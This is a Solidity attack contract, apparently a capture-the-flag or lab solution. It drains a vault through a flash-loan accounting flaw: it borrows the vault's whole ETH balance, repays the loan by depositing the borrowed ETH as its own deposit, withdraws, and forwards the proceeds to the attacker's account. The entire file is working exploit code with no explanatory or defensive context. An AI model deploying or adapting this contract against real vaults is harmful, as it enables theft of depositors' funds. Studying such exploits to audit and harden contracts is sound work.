// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

interface IAdvancedVault {
    function flashLoanETH(uint256 amount) external;
    function depositETH() external payable;
    function withdrawETH() external;
}

contract AttackFLA2 {
    IAdvancedVault public vault;
    address public owner;

    constructor(address _vault) payable {
        vault = IAdvancedVault(_vault);
        owner = msg.sender;
    }

    // Called by owner (attacker EOA) to start the flash loan.
    function attack() external {
        //require(msg.sender == owner, "not owner");
        // This call makes the vault call back into this contract's callBack()
         vault.flashLoanETH(address(vault).balance);
         vault.withdrawETH();
        
    }

    // Must match the vault's expected callback signature exactly and be payable
    // The vault will call this function and forward ETH to it.
    function callBack() external payable {
        // <-- Your on-flash-logic goes here (manipulations, bookkeeping, etc).
        // This function will be executed while flashLoanETH is active.
        // Keep it payable; otherwise the vault's call would revert.
        vault.depositETH{value: msg.value}();
    }

    // Helper to withdraw ETH from this contract to owner EOA after attack
    function withdrawToOwner() external {
        //require(msg.sender == owner, "not owner");
        (bool sent, ) = payable(owner).call{value: address(this).balance}("");
        require(sent, "transfer failed");
    }

    // Allow contract to receive ETH via self-sends etc.
    receive() external payable {
        //this.withdrawToOwner();
    }
}
